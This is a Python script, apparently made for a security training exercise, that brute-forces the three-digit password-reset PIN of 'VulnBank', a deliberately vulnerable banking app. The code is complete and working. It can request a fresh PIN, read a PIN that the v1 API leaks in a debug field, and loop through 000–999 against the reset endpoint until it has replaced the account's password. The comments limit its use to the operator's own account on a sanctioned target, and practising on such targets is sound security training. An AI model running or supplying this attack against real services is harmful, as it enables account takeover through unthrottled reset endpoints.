#!/usr/bin/env python3
"""
Brute-force VulnBank's 3-digit password-reset PIN.

The reset PIN is only 3 digits (000-999, so 1000 possibilities) and the reset
endpoint has no rate limit or lockout, so the whole range is easy to walk.

This stays ethical: point it at *your own* account on a sanctioned target. It
resets your own password, stops the moment it succeeds (so it usually sends far
fewer than 1000 requests), and waits briefly between tries to be polite to a
shared host.

Steps:
  1. (optional, --trigger) ask /api/<ver>/forgot-password for a fresh PIN
  2. try reset_pin = 000..999 against /api/<ver>/reset-password with a new password
  3. stop on the first success

Authorized use only: your own account on a sanctioned training target.

Example:
    python3 pin_bruteforce.py --base https://vulnbank.org --username sj_test_xxxx \\
        --new-password 'NewPw_123!' --trigger
"""

import argparse
import json
import time
import urllib.request
import urllib.error


def post(base_url, path, payload, timeout):
    """POST a JSON payload. Return (status, parsed_body)."""
    url = base_url.rstrip("/") + path
    data = json.dumps(payload).encode()
    request = urllib.request.Request(
        url, data=data,
        headers={"Content-Type": "application/json", "User-Agent": "day03-pin-brute"},
    )
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as error:
        body = error.read() or b"{}"
        try:
            return error.code, json.loads(body)
        except json.JSONDecodeError:
            return error.code, {}


def was_success(status, body):
    """Decide whether a reset-password response means the PIN was accepted."""
    if body.get("status") == "success":
        return True
    message = str(body.get("message", "")).lower()
    return status == 200 and "success" in message


def main():
    parser = argparse.ArgumentParser(description="Brute-force the 3-digit reset PIN on VulnBank.")
    parser.add_argument("--base", required=True)
    parser.add_argument("--username", required=True, help="your own account")
    parser.add_argument("--new-password", required=True)
    parser.add_argument("--ver", default="v2", choices=["v1", "v2", "v3"])
    parser.add_argument("--trigger", action="store_true", help="request a fresh PIN first")
    parser.add_argument("--delay", type=float, default=0.05, help="seconds between attempts")
    parser.add_argument("--timeout", type=float, default=20.0)
    args = parser.parse_args()

    if args.trigger:
        status, body = post(args.base, f"/api/{args.ver}/forgot-password",
                            {"username": args.username}, args.timeout)
        print(f"[trigger] HTTP {status} | {body.get('message', '')}")
        # v1 hands the PIN back in the response, so note it and skip the brute-force.
        leaked_pin = (body.get("debug_info") or {}).get("pin")
        if leaked_pin:
            print(f"[trigger] *** PIN LEAKED in response: {leaked_pin} (no brute-force needed) ***")

    print(f"[brute] trying 000-999 on /api/{args.ver}/reset-password ...")
    started = time.time()

    for number in range(1000):
        pin = f"{number:03d}"
        status, body = post(args.base, f"/api/{args.ver}/reset-password",
                            {"username": args.username, "reset_pin": pin,
                             "new_password": args.new_password}, args.timeout)

        if was_success(status, body):
            elapsed = time.time() - started
            print(f"[brute] SUCCESS at PIN {pin} after {number + 1} attempts "
                  f"({elapsed:.1f}s) | {body.get('message', '')}")
            return

        if number and number % 100 == 0:
            print(f"[brute] ...{number} tried")
        time.sleep(args.delay)

    print("[brute] exhausted 000-999 without success (PIN may have rotated or expired)")


if __name__ == "__main__":
    main()
